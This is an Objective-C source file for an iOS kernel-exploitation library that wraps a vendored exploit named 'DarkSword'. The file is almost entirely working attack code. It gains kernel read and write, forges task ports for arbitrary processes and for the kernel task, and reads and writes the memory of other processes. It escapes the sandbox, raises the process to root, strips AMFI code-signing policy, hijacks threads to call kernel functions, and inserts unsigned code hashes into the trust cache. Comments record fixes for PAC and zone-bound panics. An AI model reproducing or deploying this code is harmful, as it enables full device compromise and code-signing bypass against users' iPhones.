//
//  KXP.m — DarkSword kernel-primitive facade (see KXP.h)
//

#import <Foundation/Foundation.h>
#include <stdio.h>
#include <stdarg.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <stdint.h>
#include <stdbool.h>
#include <semaphore.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
/* iOS SDK ships <mach/mach_vm.h> as an "#error" stub and does not declare the
 * mach_vm_* prototypes. Declare the two we use locally (same approach as
 * KernelPrimitives.m / KPTaskPort.m). */
extern kern_return_t mach_vm_read_overwrite(vm_map_t target_task,
                                            mach_vm_address_t address,
                                            mach_vm_size_t size,
                                            mach_vm_address_t data,
                                            mach_vm_size_t *outsize);
extern kern_return_t mach_vm_write(vm_map_t target_task,
                                   mach_vm_address_t address,
                                   vm_offset_t data,
                                   mach_msg_type_number_t dataCnt);

#include "KXP.h"

/* vendored DarkSword */
#include "vendor/kexploit/kexploit_opa334.h"
#include "vendor/kexploit/krw.h"
#include "vendor/kexploit/xpaci.h"
#include "vendor/kexploit/kutils.h"
#include "vendor/kexploit/offsets.h"
#include "sandbox_escape.h"
#include "vendor/kpf/patchfinder.h"
#include "vendor/XPF/src/xpf.h"

/* declared in kutils.m but missing from kutils.h */
extern uint64_t task_get_ipc_port_object(uint64_t task, mach_port_t port);

/* ---- vendored globals ---- */
extern uint64_t g_kernel_base;
extern uint64_t g_kernel_slide;
extern uint64_t rwSocketPcb;
extern uint64_t controlSocketPcb;
extern bool     gIsPACSupported;
extern bool     gIsA18Above;

#define KXP_KERNEL_TEXT_STATIC_BASE 0xfffffff007004000ULL
#define KXP_MH_MAGIC64              0x100000cfeedfacfULL
/* sizeof(struct ipc_port) on 18.x = 144 (0x90) — the "ipc ports" zalloc zone
 * element size reported by panic-full-2026-11-30-050013 (zone bound checks).
 * Copying 0x100 bytes over a live port object clobbered the neighbouring
 * objects; teardown then freed a pointer that was no longer the start of an
 * allocation and panicked. Copy exactly one object. */
#define KXP_IPC_PORT_HDR_COPY       0x90

/* arm64e: ipc_port.ip_kobject is a DA-key signed pointer. Writing a raw
 * (unauthenticated) task address makes the kernel's later `authing x16` fail
 * with "PAC failure from kernel with DA key" (panic-full-...-223632 / -235621).
 *
 * kutils.m's proc_task() uses kread_signed() = ksign(kread_ptr()) which calls
 * xpaci() first — that STRIPS the kernel's own PAC signature, then ksign() only
 * ORs pac_mask (a sign-extension, not a real PAC tag). The result is a bare
 * address and the kernel rejects it at auth time.
 *
 * Correct approach: read the kernel's ALREADY-SIGNED pr_task pointer straight
 * from proc_ro with kread64() (no xpaci), and use that exact value as
 * ip_kobject. The kernel signed it for this very field, so auth passes. */
static uint64_t kxp_signed_task_for_proc(uint64_t proc) {
    if (!is_kaddr_valid(proc)) return 0;
    uint64_t proc_ro = kread64(proc + off_proc_p_proc_ro);
    if (!is_kaddr_valid(proc_ro)) return 0;
    uint64_t task_ptr = kread64(proc_ro + off_proc_ro_pr_task); /* kernel-signed */
    /* PAC tag replaces the top bits, so is_kaddr_valid() (which requires
     * 0xfffff...) rejects a valid signed pointer. Validate the xpaci-stripped
     * address instead; return the ORIGINAL signed value for ip_kobject. */
    if (!is_kaddr_valid(xpaci(task_ptr))) return 0;
    return task_ptr;
}

/* ---- module state ---- */
static bool     g_bootstrapped = false;
static int      g_boot_rc      = KXP_OK;
static char     g_err[512]     = "no error";
static bool     g_kcall_on     = false;
static uint64_t g_kcall_gadget = 0;
static uint64_t g_tc_list      = 0;
static uint64_t g_kalloc_data  = 0;
/* physmap translation symbols (resolved by kxp_translation_probe, read-only) */
static uint64_t g_cpu_ttep     = 0;
static uint64_t g_gvirtbase    = 0;
static uint64_t g_gphysbase    = 0;
static uint64_t g_gphyssize    = 0;
static uint64_t g_ptov_table   = 0;
static uint64_t g_t1sz_boot_xpf = 0;
static uint64_t g_pointer_mask  = 0;
static uint64_t g_tt_l1_mask    = 0;

const char *kxp_last_error(void) { return g_err; }

static void kxp_err(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_err, sizeof(g_err), fmt, ap);
    va_end(ap);
    fprintf(stderr, "[KXP] %s\n", g_err);
}

/* Called from the vendored exploit on a hard failure. Never kill the host. */
void kxp_thread_abort(int code) {
    pthread_exit((void *)(intptr_t)code);
}

/* ============================================================
 *  phase 1 — exploit + KASLR
 * ============================================================ */

static void *kxp_exploit_thread(void *arg) {
    int *out = (int *)arg;
    *out = kexploit_opa334();
    return NULL;
}

int kxp_bootstrap(void) {
    if (g_bootstrapped) return g_boot_rc;
    g_bootstrapped = true;

    int rc = -1;
    int t_rc = -1;
    pthread_t t;
    if (pthread_create(&t, NULL, kxp_exploit_thread, &t_rc) != 0) {
        kxp_err("pthread_create failed");
        g_boot_rc = KXP_ERR_EXPLOIT;
        return g_boot_rc;
    }
    pthread_join(t, NULL);
    rc = t_rc;                                 /* -1 => worker aborted via FAILURE */
    if (rc != 0) {
        kxp_err("exploit thread aborted (stage code %d) — offsets/build unsupported?", rc);
        g_boot_rc = KXP_ERR_EXPLOIT;
        return g_boot_rc;
    }

    if (!g_kernel_base) {
        kxp_err("kernel base not recovered");
        g_boot_rc = KXP_ERR_KBASE;
        return g_boot_rc;
    }
    uint64_t magic = kread64(g_kernel_base);
    if (magic != KXP_MH_MAGIC64) {
        kxp_err("kernel base 0x%llx has bad magic 0x%llx", g_kernel_base, magic);
        g_boot_rc = KXP_ERR_KBASE;
        return g_boot_rc;
    }
    /* The socket primitive must be readable; if not, rw is not stable.
     * Verify through the leaked inpcb pointers the exploit populated (same
     * shape as krw_sockets_leak_forever), NOT kernel_base + off_inpcb_inp_socket
     * (that offset is a Mach-O header field, not a socket pointer). */
    uint64_t rwSock = kread64(rwSocketPcb + off_inpcb_inp_socket);
    uint64_t ctlSock = kread64(controlSocketPcb + off_inpcb_inp_socket);
    if (!is_kaddr_valid(rwSock) || !is_kaddr_valid(ctlSock)) {
        kxp_err("socket primitives not readable after leak");
        g_boot_rc = KXP_ERR_PRIMITIVE;
        return g_boot_rc;
    }

    g_boot_rc = KXP_OK;
    g_err[0] = 0;
    return g_boot_rc;
}

uint64_t kxp_kbase(void)  { return g_kernel_base; }
uint64_t kxp_kslide(void) { return g_kernel_slide; }
uint64_t kxp_sym(uint64_t static_va) { return static_va + g_kernel_slide; }

/* ============================================================
 *  phase 2 — kernel memory
 * ============================================================ */

uint64_t kxp_kread64(uint64_t a) { return kread64(a); }
uint32_t kxp_kread32(uint64_t a) { return kread32(a); }
uint16_t kxp_kread16(uint64_t a) { return kread16(a); }
uint8_t  kxp_kread8 (uint64_t a) { return (uint8_t)(kread32(a) & 0xff); }
uint64_t kxp_kread_ptr(uint64_t a) { return kread_ptr(a); }
void kxp_kread(uint64_t a, void *buf, size_t len) { kreadbuf(a, buf, len); }

void kxp_kwrite64(uint64_t a, uint64_t v) { kwrite64(a, v); }
void kxp_kwrite32(uint64_t a, uint32_t v) { kwrite32(a, v); }
void kxp_kwrite16(uint64_t a, uint16_t v) { kwrite16(a, v); }

void kxp_kwrite8(uint64_t a, uint8_t v) {
    uint64_t w = kread64(a);
    kwrite64(a, (w & ~0xffULL) | (uint64_t)v);
}
void kxp_kwrite(uint64_t a, const void *buf, size_t len) { kwritebuf(a, buf, len); }

/* ============================================================
 *  phase 3 — proc / task graph
 * ============================================================ */

uint64_t kxp_proc_self(void) { return proc_self(); }
uint64_t kxp_task_self(void) { return task_self(); }

uint64_t kxp_proc_find(pid_t pid) {
    uint64_t p = proc_find(pid);
    return (p == (uint64_t)-1) ? 0 : p;
}

uint64_t kxp_proc_find_name(const char *name) {
    uint64_t p = proc_find_by_name(name);
    return (p == (uint64_t)-1) ? 0 : p;
}

uint64_t kxp_proc_task(uint64_t proc) {
    if (!is_kaddr_valid(proc)) return 0;
    return proc_task(proc);
}

pid_t kxp_proc_pid(uint64_t proc) {
    if (!is_kaddr_valid(proc)) return -1;
    return (pid_t)kread32(proc + off_proc_p_pid);
}

const char *kxp_proc_name(uint64_t proc) {
    if (!is_kaddr_valid(proc)) return NULL;
    return proc_get_p_name(proc);
}

/* Scan proc_ro for the ucred slot; covers builds whose offset drifted. */
static uint64_t kxp_ucred_scan(uint64_t proc) {
    uint64_t proc_ro = kread_ptr(proc + off_proc_p_proc_ro);
    if (!is_kaddr_valid(proc_ro)) return 0;
    for (uint32_t off = 0x10; off <= 0x48; off += 8) {
        uint64_t cands[2];
        cands[0] = kread_smrptr(proc_ro + off);
        cands[1] = kread_ptr(proc_ro + off);
        for (int i = 0; i < 2; i++) {
            uint64_t u = cands[i];
            if (!is_kaddr_valid(u)) continue;
            uint64_t lbl = kread_ptr(u + off_ucred_cr_label);
            if (!is_kaddr_valid(lbl)) continue;
            if (is_kaddr_valid(kread_ptr(lbl + off_label_l_perpolicy_sandbox)))
                return u;
        }
    }
    return 0;
}

uint64_t kxp_proc_ucred(uint64_t proc) {
    if (!is_kaddr_valid(proc)) return 0;
    uint64_t proc_ro = kread_ptr(proc + off_proc_p_proc_ro);
    if (!is_kaddr_valid(proc_ro)) return 0;
    uint64_t u = kread_smrptr(proc_ro + off_proc_ro_p_ucred);
    if (is_kaddr_valid(u)) {
        if (is_kaddr_valid(kread_ptr(u + off_ucred_cr_label))) return u;
    }
    return kxp_ucred_scan(proc);
}

uint64_t kxp_proc_label(uint64_t proc) {
    uint64_t u = kxp_proc_ucred(proc);
    if (!is_kaddr_valid(u)) return 0;
    return kread_ptr(u + off_ucred_cr_label);
}

/* ============================================================
 *  phase 4 — task ports + cross-process memory
 * ============================================================ */

/*
 * Splice: clone the header of our own task port (so io_bits / right bits are
 * those of a live TASK port), then re-point ip_kobject at the target task.
 * The kernel checks task_for_pid() at port-acquisition time, never at use
 * time, so the resulting right is accepted by mach_vm_*.
 *
 * Ports are intentionally leaked (never deallocated): the cloned refcounts
 * still describe our own task, so deallocating would task_deallocate() the
 * wrong task. One forged right per pid for the life of the process is the
 * safe trade.
 */
mach_port_t kxp_task_port_for_pid(pid_t pid) {
    static struct { pid_t pid; mach_port_t port; } cache[64];
    static int n = 0;
    for (int i = 0; i < n; i++)
        if (cache[i].pid == pid) return cache[i].port;

    uint64_t proc = kxp_proc_find(pid);
    if (!is_kaddr_valid(proc)) {
        kxp_err("task_port: pid %d not found", pid);
        return MACH_PORT_NULL;
    }
    uint64_t tt = kxp_proc_task(proc);
    if (!is_kaddr_valid(tt)) {
        kxp_err("task_port: pid %d task invalid", pid);
        return MACH_PORT_NULL;
    }

    uint64_t self_task = kxp_task_self();
    uint64_t src_ipc   = task_get_ipc_port_object(self_task, mach_task_self());
    if (!is_kaddr_valid(src_ipc)) {
        kxp_err("task_port: own task port ipc_port invalid");
        return MACH_PORT_NULL;
    }
    /* sizeof_ipc_entry is only ever initialised by the 17.0 block, so prove
     * the ipc-table walk landed on our own task port before trusting it: a
     * live TASK port's ip_kobject must be the task itself. */
    if (kread_ptr(src_ipc + off_ipc_port_ip_kobject) != self_task) {
        kxp_err("task_port: ipc walk inconsistent (sizeof_ipc_entry=0x%x); "
                "refusing splice", sizeof_ipc_entry);
        return MACH_PORT_NULL;
    }

    mach_port_t np = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &np) != KERN_SUCCESS) {
        kxp_err("task_port: mach_port_allocate failed");
        return MACH_PORT_NULL;
    }
    uint64_t np_ipc = task_get_ipc_port_object(self_task, np);
    if (!is_kaddr_valid(np_ipc)) {
        kxp_err("task_port: new port ipc_port invalid");
        mach_port_deallocate(mach_task_self(), np);
        return MACH_PORT_NULL;
    }

    /* Copy the full 0x90-byte ipc_port header so ip_bits/IPC_PORT_TYPE etc.
     * mark the new port as a TASK port. Writing only ip_kobject leaves it a
     * plain RECEIVE port -> mach_vm_allocate rejects it with EXC_GUARD
     * "INVALID_OPTIONS on mach port 0" (crash 232245/232447).
     *
     * 2026-12-04 PAC panic fix: ip_kobject is a DA-key signed pointer on
     * arm64e. Patch the signed task pointer into the header BEFORE the single
     * zone-safe copy. No naked kwrite64; all writes go through
     * kwrite_zone_element() (0x20-aligned, zone-safe). */
    uint8_t hdr[KXP_IPC_PORT_HDR_COPY];
    kreadbuf(src_ipc, hdr, sizeof(hdr));
    /* Use the kernel's OWN signed pr_task pointer (kread64, no xpaci).
     * kxp_proc_task()/kread_signed() stripped the PAC tag and caused the
     * DA-key auth panic. This value is signed for ip_kobject already. */
    uint64_t signed_tt = kxp_signed_task_for_proc(proc);
    if (signed_tt == 0) {
        kxp_err("task_port: signed task pointer unavailable");
        return MACH_PORT_NULL;
    }
    if (off_ipc_port_ip_kobject + 8 <= sizeof(hdr)) {
        memcpy(hdr + off_ipc_port_ip_kobject, &signed_tt, sizeof(signed_tt));
    }
    kwrite_zone_element(np_ipc, hdr, sizeof(hdr));

    if (mach_port_insert_right(mach_task_self(), np, np, MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS) {
        kxp_err("task_port: insert_right failed");
        return MACH_PORT_NULL;
    }

    if (n < (int)(sizeof(cache)/sizeof(cache[0]))) {
        cache[n].pid = pid;
        cache[n].port = np;
        n++;
    }
    return np;
}

/*
 * Convenience: pid 0 is kernproc; pr_task is kernel_task. On devices with
 * SPTM/PPL the "kernel task port" is not a first-class handle you should
 * rely on — kread/kwrite is the real primitive. Kept for API completeness.
 */
mach_port_t kxp_kernel_task_port(void) {
    uint64_t kp = kxp_proc_find(0);
    if (!is_kaddr_valid(kp)) {
        kxp_err("kernel_task_port: pid 0 not reachable");
        return MACH_PORT_NULL;
    }
    /* build the port for the kernel task directly (pid lookup would fail) */
    uint64_t tt = kxp_proc_task(kp);
    if (!is_kaddr_valid(tt)) {
        kxp_err("kernel_task_port: kernel_task invalid");
        return MACH_PORT_NULL;
    }
    uint64_t self_task = kxp_task_self();
    uint64_t src_ipc   = task_get_ipc_port_object(self_task, mach_task_self());
    uint64_t np_ipc    = 0;
    mach_port_t np = MACH_PORT_NULL;
    if (!is_kaddr_valid(src_ipc)) return MACH_PORT_NULL;
    if (kread_ptr(src_ipc + off_ipc_port_ip_kobject) != self_task) {
        kxp_err("kernel_task_port: ipc walk inconsistent; refusing splice");
        return MACH_PORT_NULL;
    }
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &np) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    np_ipc = task_get_ipc_port_object(self_task, np);
    if (!is_kaddr_valid(np_ipc)) return MACH_PORT_NULL;
    /* Same kernel-signed pr_task fix as kxp_task_port_for_pid. */
    uint8_t hdr[KXP_IPC_PORT_HDR_COPY];
    kreadbuf(src_ipc, hdr, sizeof(hdr));
    uint64_t signed_tt = kxp_signed_task_for_proc(kp);
    if (signed_tt == 0) return MACH_PORT_NULL;
    if (off_ipc_port_ip_kobject + 8 <= sizeof(hdr)) {
        memcpy(hdr + off_ipc_port_ip_kobject, &signed_tt, sizeof(signed_tt));
    }
    kwrite_zone_element(np_ipc, hdr, sizeof(hdr));
    if (mach_port_insert_right(mach_task_self(), np, np, MACH_MSG_TYPE_MAKE_SEND) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    return np;
}

int kxp_proc_read(pid_t pid, uint64_t remote_va, void *buf, size_t len) {
    mach_port_t tp = kxp_task_port_for_pid(pid);
    if (tp == MACH_PORT_NULL) return KXP_ERR_TASKPORT;
    mach_vm_size_t out = 0;
    kern_return_t kr = mach_vm_read_overwrite(tp, (mach_vm_address_t)remote_va,
                                              (mach_vm_size_t)len,
                                              (mach_vm_address_t)buf, &out);
    if (kr != KERN_SUCCESS) {
        kxp_err("proc_read(%d, 0x%llx, %zu): kr=0x%x", pid, remote_va, len, kr);
        return KXP_ERR_VMOP;
    }
    return (out == len) ? 0 : KXP_ERR_VMOP;
}

int kxp_proc_write(pid_t pid, uint64_t remote_va, const void *buf, size_t len) {
    mach_port_t tp = kxp_task_port_for_pid(pid);
    if (tp == MACH_PORT_NULL) return KXP_ERR_TASKPORT;
    kern_return_t kr = mach_vm_write(tp, (mach_vm_address_t)remote_va,
                                     (vm_offset_t)buf, (mach_msg_type_number_t)len);
    if (kr != KERN_SUCCESS) {
        kxp_err("proc_write(%d, 0x%llx, %zu): kr=0x%x", pid, remote_va, len, kr);
        return KXP_ERR_VMOP;
    }
    return 0;
}

/* ============================================================
 *  phase 5 — privilege / policy
 * ============================================================ */

int kxp_escape_sandbox(void) {
    uint64_t sp = kxp_proc_self();
    if (!is_kaddr_valid(sp)) return KXP_ERR_ARG;
    return sandbox_escape(sp);
}

int kxp_elevate_root(void) {
    uint64_t sp = kxp_proc_self();
    if (!is_kaddr_valid(sp)) return KXP_ERR_ARG;
    return sandbox_elevate_to_root(sp);
}

/* Drop the per-credential AMFI label slot. After this the cred carries no
 * AMFI policy, so amfi_* checks stop restricting this process (library
 * validation / cs enforcement are skipped for it). */
void kxp_label_slot_clear(uint64_t label, uint32_t slot_off) {
    /* struct label lives in a 32-byte (0x20) MAC Labels zone element. A
     * plain kwrite64() uses early_kwrite64 -> kwrite32bytes, which always
     * writes 0x20 bytes starting at the target. With slot_off=0x8 that
     * spans label+0x8..+0x28 and overflows the 0x20 element, producing
     * "zone bound checks: buffer <label>+0x8 length 32 overflows object
     * size 32 in zone [MAC Labels]" (panic-full-...-145045 / 145423).
     * Re-write the whole 0x20-byte element with a read-modify-write so the
     * primitive stays inside the zone boundary. */
    uint8_t elem[0x20];
    kreadbuf(label, elem, sizeof(elem));
    fprintf(stderr,
            "[KXP] label_slot_clear: label=0x%llx off=0x%x elem=["
            "0x%llx 0x%llx 0x%llx 0x%llx]\n",
            (unsigned long long)label, slot_off,
            (unsigned long long)*(uint64_t *)(elem + 0x00),
            (unsigned long long)*(uint64_t *)(elem + 0x08),
            (unsigned long long)*(uint64_t *)(elem + 0x10),
            (unsigned long long)*(uint64_t *)(elem + 0x18));
    fflush(stderr);
    *(uint64_t *)(elem + slot_off) = 0;
    fprintf(stderr, "[KXP] label_slot_clear: calling kwrite_zone_element(len=0x%x)\n",
            (unsigned)sizeof(elem));
    fflush(stderr);
    kwrite_zone_element(label, elem, sizeof(elem));
    fprintf(stderr, "[KXP] label_slot_clear: writeback done\n");
    fflush(stderr);
}

int kxp_amfi_allow_pid(pid_t pid) {
    uint64_t proc = kxp_proc_find(pid);
    if (!is_kaddr_valid(proc)) return KXP_ERR_ARG;
    uint64_t label = kxp_proc_label(proc);
    if (!is_kaddr_valid(label)) return KXP_ERR_ARG;
    uint64_t slot = kread64(label + off_label_l_perpolicy_amfi);
    fprintf(stderr, "[KXP] amfi_allow_pid %d: proc=0x%llx label=0x%llx "
                    "amfi_off=0x%x slot=0x%llx\n",
            pid, (unsigned long long)proc, (unsigned long long)label,
            off_label_l_perpolicy_amfi, (unsigned long long)slot);
    fflush(stderr);
    if (!slot) return 0;
    kxp_label_slot_clear(label, off_label_l_perpolicy_amfi);
    return 1;
}

int kxp_amfi_allow_self(void) { return kxp_amfi_allow_pid(getpid()); }

/* ============================================================
 *  phase 6 — kernelcache symbols / kcall / codesign
 * ============================================================ */

int kxp_xpf_init(void) {
    if (grab_kernelcache() != 0) {
        kxp_err("xpf: kernelcache grab failed (needs sandbox escape first)");
        return KXP_ERR_NO_XPF;
    }
    NSString *kc = [NSString stringWithFormat:@"%@/Documents/kc", NSHomeDirectory()];
    if (xpf_start_with_kernel_path(kc.fileSystemRepresentation) != 0) {
        kxp_err("xpf: start failed: %s", xpf_get_error());
        return KXP_ERR_NO_XPF;
    }

    printf("[KXP] XPF kernel %s base=0x%llx entry=0x%llx\n",
           gXPF.kernelVersionString ?: "?", gXPF.kernelBase, gXPF.kernelEntry);

    /* Resolve everything we need while the mapped kernel is still live. */
    g_kcall_gadget = xpf_item_resolve("kernelGadget.kcall_return");
    g_tc_list      = xpf_item_resolve("kernelSymbol.pmap_image4_trust_caches");
    g_kalloc_data  = xpf_item_resolve("kernelSymbol.kalloc_data_external");

    printf("[KXP] kcall gadget    = 0x%llx\n", g_kcall_gadget);
    printf("[KXP] trust_cache list= 0x%llx\n", g_tc_list);
    printf("[KXP] kalloc_data     = 0x%llx\n", g_kalloc_data);

    /* Resolve the physmap translation symbols while the kernelcache is still
     * mapped. Read-only: no kernel writes, safe on a live device. */
    int tr_rc = kxp_translation_probe();
    printf("[KXP] translation probe rc=%d\n", tr_rc);

    xpf_stop();
    return KXP_OK;
}

/* Read-only probe of the translation/physmap symbol set. XPF declares both
 * sets as xpf_supported_always, so these resolve on arm64e/iOS 18.1 even
 * though gPerfKRWSet/gArm64KcallSet are excluded there. This is the prep step
 * for a future physmap RO-zone writer: it only resolves and prints values,
 * never writes kernel memory, so it is safe to run on a live device. */
int kxp_translation_probe(void) {
    if (!xpf_set_is_supported("translation")) {
        kxp_err("translation: XPF set unsupported");
        return -1;
    }
    g_cpu_ttep      = xpf_item_resolve("kernelSymbol.cpu_ttep");
    g_gvirtbase     = xpf_item_resolve("kernelSymbol.gVirtBase");
    g_gphysbase     = xpf_item_resolve("kernelSymbol.gPhysBase");
    g_gphyssize     = xpf_item_resolve("kernelSymbol.gPhysSize");
    g_ptov_table    = xpf_item_resolve("kernelSymbol.ptov_table");
    g_t1sz_boot_xpf = xpf_item_resolve("kernelConstant.T1SZ_BOOT");
    g_pointer_mask  = xpf_item_resolve("kernelConstant.pointer_mask");
    g_tt_l1_mask    = xpf_item_resolve("kernelConstant.ARM_TT_L1_INDEX_MASK");

    printf("[KXP][XPF] cpu_ttep      = 0x%llx\n", (unsigned long long)g_cpu_ttep);
    printf("[KXP][XPF] gVirtBase     = 0x%llx\n", (unsigned long long)g_gvirtbase);
    printf("[KXP][XPF] gPhysBase     = 0x%llx\n", (unsigned long long)g_gphysbase);
    printf("[KXP][XPF] gPhysSize     = 0x%llx\n", (unsigned long long)g_gphyssize);
    printf("[KXP][XPF] ptov_table    = 0x%llx\n", (unsigned long long)g_ptov_table);
    printf("[KXP][XPF] T1SZ_BOOT     = 0x%llx\n", (unsigned long long)g_t1sz_boot_xpf);
    printf("[KXP][XPF] pointer_mask  = 0x%llx\n", (unsigned long long)g_pointer_mask);
    printf("[KXP][XPF] ARM_TT_L1_MSK = 0x%llx\n", (unsigned long long)g_tt_l1_mask);
    fflush(stdout);

    /* The kernelcache is mapped only while xpf_start_with_kernel_path is
     * active. Call this from inside kxp_xpf_init before xpf_stop(); a caller
     * that invokes it standalone must re-run xpf_start itself. */
    bool core_ok = g_gvirtbase && g_gphysbase && g_gphyssize && g_ptov_table;
    if (!core_ok)
        kxp_err("translation: core symbols unresolved (virt/phys/ptov)");
    return core_ok ? 0 : -1;
}

uint64_t kxp_xpf_cpu_ttep(void)    { return g_cpu_ttep; }
uint64_t kxp_xpf_gvirtbase(void)   { return g_gvirtbase; }
uint64_t kxp_xpf_gphysbase(void)   { return g_gphysbase; }
uint64_t kxp_xpf_gphyssize(void)   { return g_gphyssize; }
uint64_t kxp_xpf_ptov_table(void)  { return g_ptov_table; }

uint64_t kxp_kcall_gadget(void) { return g_kcall_gadget; }
int kxp_kcall_available(void) {
#ifdef KXP_KCALL_VERIFIED
    return 1;
#else
    return 0;
#endif
}
void kxp_kcall_enable(int enable) { g_kcall_on = (enable != 0); }

/*
 * Kernel function call by hijacking a thread's arm_saved_state64.
 *
 * The mechanism: a worker parks inside read() on an empty pipe; we edit its
 * saved state so the syscall return path restores our pc/lr/args and tails
 * into fn() in EL1 on the thread's kernel stack; the XPF kcall_return gadget
 * unwinds back into the syscall path so userland read() simply returns.
 *
 * DISABLED AT BUILD TIME. The layout constants below are verified for
 * arm_saved_state64 (lr 0xf0, sp 0xf8, pc 0x100) but the state that actually
 * matters for an EL1 tail-call is arm_kernel_saved_state, whose base and
 * pc/lr offsets differ per build (offsets.h exposes only its sp at 0x60).
 * Shipping a guessed pc write here panics the device, so the body is compiled
 * out until KXP_KCALL_VERIFIED is defined after checking, on the target
 * kernelcache:
 *   - the arm_kernel_saved_state base inside the thread's kstack
 *   - offsetof(arm_kernel_saved_state, pc) and (arm_kernel_saved_state, lr)
 *   - that thread->machine.contextData is not the structure being used
 * See README "kcall" for the procedure.
 */
#ifndef KXP_KCALL_VERIFIED
int kxp_kcall(uint64_t fn,
              uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3,
              uint64_t a4, uint64_t a5, uint64_t a6, uint64_t a7,
              uint64_t *ret) {
    (void)fn; (void)a0; (void)a1; (void)a2; (void)a3;
    (void)a4; (void)a5; (void)a6; (void)a7; (void)ret;
    kxp_err("kcall: compiled out (KXP_KCALL_VERIFIED undefined); "
            "verify arm_kernel_saved_state pc/lr/base on this kernelcache first");
    return KXP_ERR_KCALL;
}
#else  /* KXP_KCALL_VERIFIED */
static pthread_t       g_kc_thread;
static int             g_kc_pipe[2] = {-1, -1};
static sem_t           g_kc_ready;
static mach_port_t     g_kc_tport = MACH_PORT_NULL;
static pthread_mutex_t g_kc_lock = PTHREAD_MUTEX_INITIALIZER;

static void *kxp_kcall_worker(void *arg) {
    (void)arg;
    g_kc_tport = mach_thread_self();
    sem_post(&g_kc_ready);
    char c;
    for (;;) {                       /* one iteration == one kcall */
        if (read(g_kc_pipe[0], &c, 1) != 1) break;
    }
    return NULL;
}

int kxp_kcall(uint64_t fn,
              uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3,
              uint64_t a4, uint64_t a5, uint64_t a6, uint64_t a7,
              uint64_t *ret) {
    if (!g_kcall_on)     { kxp_err("kcall: not enabled (kxp_kcall_enable(1))"); return KXP_ERR_KCALL; }
    if (!g_kcall_gadget) { kxp_err("kcall: gadget unresolved (run kxp_xpf_init)"); return KXP_ERR_KCALL; }
    if (!is_kaddr_valid(fn)) { kxp_err("kcall: fn is not a kernel address"); return KXP_ERR_ARG; }

    pthread_mutex_lock(&g_kc_lock);
    int rc = KXP_OK;

    if (!g_kc_thread) {
        if (pipe(g_kc_pipe) != 0) { rc = KXP_ERR_KCALL; goto out; }
        sem_init(&g_kc_ready, 0, 0);
        if (pthread_create(&g_kc_thread, NULL, kxp_kcall_worker, NULL) != 0) {
            rc = KXP_ERR_KCALL; goto out;
        }
        sem_wait(&g_kc_ready);
    }

    {
        uint64_t task  = kxp_task_self();
        uint64_t th    = task_get_ipc_port_kobject(task, g_kc_tport);
        uint64_t state = 0;
        if (!is_kaddr_valid(th)) { rc = KXP_ERR_KCALL; goto out; }
        state = kread_ptr(th + off_thread_machine_contextdata);
        if (!is_kaddr_valid(state)) { rc = KXP_ERR_KCALL; goto out; }

        uint8_t snap[0x120];
        kreadbuf(state, snap, sizeof(snap));

        uint64_t args[8] = {a0,a1,a2,a3,a4,a5,a6,a7};
        for (int i = 0; i < 8; i++)
            kwrite64(state + (uint64_t)i * 8, args[i]);          /* x0..x7 */

        kwrite64(state + off_arm_saved_state64_pc, fn);
        kwrite64(state + off_arm_saved_state64_lr, g_kcall_gadget);
        /* sp sits directly after lr in arm_saved_state64 */
        kwrite64(state + off_arm_saved_state64_lr + 8,
                 kread_ptr(th + off_thread_machine_kstackptr) - 0x200);

        char one = 1;
        (void)write(g_kc_pipe[1], &one, 1);
        usleep(20000);

        kwritebuf(state, snap, sizeof(snap));

        if (ret && is_kaddr_valid(a0))
            *ret = kread64(a0);
    }

out:
    pthread_mutex_unlock(&g_kc_lock);
    if (rc != KXP_OK) kxp_err("kcall: setup failed");
    return rc;
}
#endif /* KXP_KCALL_VERIFIED */

/*
 * Link one trust-cache entry so an unsigned image becomes executable.
 *
 * trust_cache_module1 layout:
 *   u32 version (=1) | u8 uuid[16] | u32 num_entries (=1) |
 *   entry[1] { u8 cdhash[20]; u32 hash_type (=2, SHA-256) }
 *
 * `mod_kaddr` is a writable kernel scratch of >= 0x30 bytes obtained from a
 * kernel allocator. The final link flips pmap_image4_trust_caches; that head
 * is PPL-protected on 18.x/A17, so those builds must route the write through
 * the pmap routine via kcall instead of a raw kwrite. This function performs
 * the raw form and refuses when handed mod_kaddr == 0.
 */
int kxp_trust_cache_add(const uint8_t cdhash[20], uint64_t mod_kaddr) {
    if (!g_tc_list) { kxp_err("tc: pmap_image4_trust_caches unresolved"); return KXP_ERR_NO_XPF; }
    if (!cdhash)    return KXP_ERR_ARG;
    if (!is_kaddr_valid(mod_kaddr)) {
        kxp_err("tc: need a kernel scratch (mod_kaddr) from your allocator");
        return KXP_ERR_KCALL;
    }

    const size_t entry_at = 4 + 16 + 4;
    uint8_t buf[64];
    memset(buf, 0, sizeof(buf));
    *(uint32_t *)&buf[0]  = 1;                /* version      */
    *(uint32_t *)&buf[20] = 1;                /* num_entries  */
    memcpy(&buf[entry_at], cdhash, 20);       /* cdhash       */
    *(uint32_t *)&buf[entry_at + 20] = 2;     /* hash_type    */
    kwritebuf(mod_kaddr, buf, entry_at + 24);

    uint64_t old = kread_ptr(g_tc_list);
    kwrite64(g_tc_list, mod_kaddr);
    printf("[KXP] trust cache: linked 0x%llx (was 0x%llx)\n", mod_kaddr, old);
    return KXP_OK;
}
